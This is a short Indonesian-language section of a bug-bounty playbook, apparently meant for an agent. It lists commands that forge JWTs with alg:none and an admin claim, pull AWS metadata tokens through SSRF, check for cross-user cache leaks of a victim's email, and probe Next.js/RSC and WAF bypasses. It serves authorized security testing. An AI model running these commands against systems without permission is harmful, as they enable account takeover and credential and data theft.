# 5. Perintah yang bisa dijalankan

## 5. Perintah yang bisa dijalankan

```bash
# 1. Uji JWT tanpa menyentuh target (decode, alg:none, HS256-confusion)
python3 ~/.hermes/skills/security/web-class-playbook/scripts/jwt_lab.py --token "$TOKEN"
python3 ~/.hermes/skills/security/web-class-playbook/scripts/jwt_lab.py --forge none --claims '{"sub":"admin"}' --token "$TOKEN"
python3 ~/.hermes/skills/security/web-class-playbook/scripts/jwt_lab.py --confuse --pem jwks.pem --token "$TOKEN"

# 2. Uji IMDS dari target SSRF (jalankan hanya di program yang mengizinkan)
curl -s -X PUT "http://TARGET/fetch?url=http://169.254.169.254/latest/api/token" \
  -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'

# 3. Bukti cache lintas-pengguna
curl -si "https://TARGET/akun.css" | grep -iE 'x-cache|cache-control|age'
curl -si "https://TARGET/akun.css" | grep -c '<email-korban>'

# 4. Uji kelas Next.js / NextAuth / RSC (argumen WAJIB: URL)
python3 /root/bugbounty/tools/poc_nextjs.py https://TARGET            # 10 uji: source-map, RSC, callback, image, action, middleware
python3 /root/bugbounty/tools/rsc_action_uji.py https://TARGET        # id server-action dari bundel

# 5. Uji cache (argumen WAJIB: URL)
python3 /root/bugbounty/tools/cache_uji.py https://TARGET             # deception/poisoning + baseline 503
python3 /root/bugbounty/tools/waf_rung.py https://TARGET              # ukur payload per rung WAF

# 6. Gerbang informatif sebelum menulis laporan
python3 /root/bugbounty/tools/gate_informatif.py --uji "IMDS kredensial role bocor: AKIA... (sha8)"
```

Alat-alat di atas menulis hasil ke `/root/bugbounty/queue/<NAMA>-<host>.jsonl` — baca berkas itu
untuk angka "kandidat: N" yang bisa dikutip, bukan ringkasan di layar.

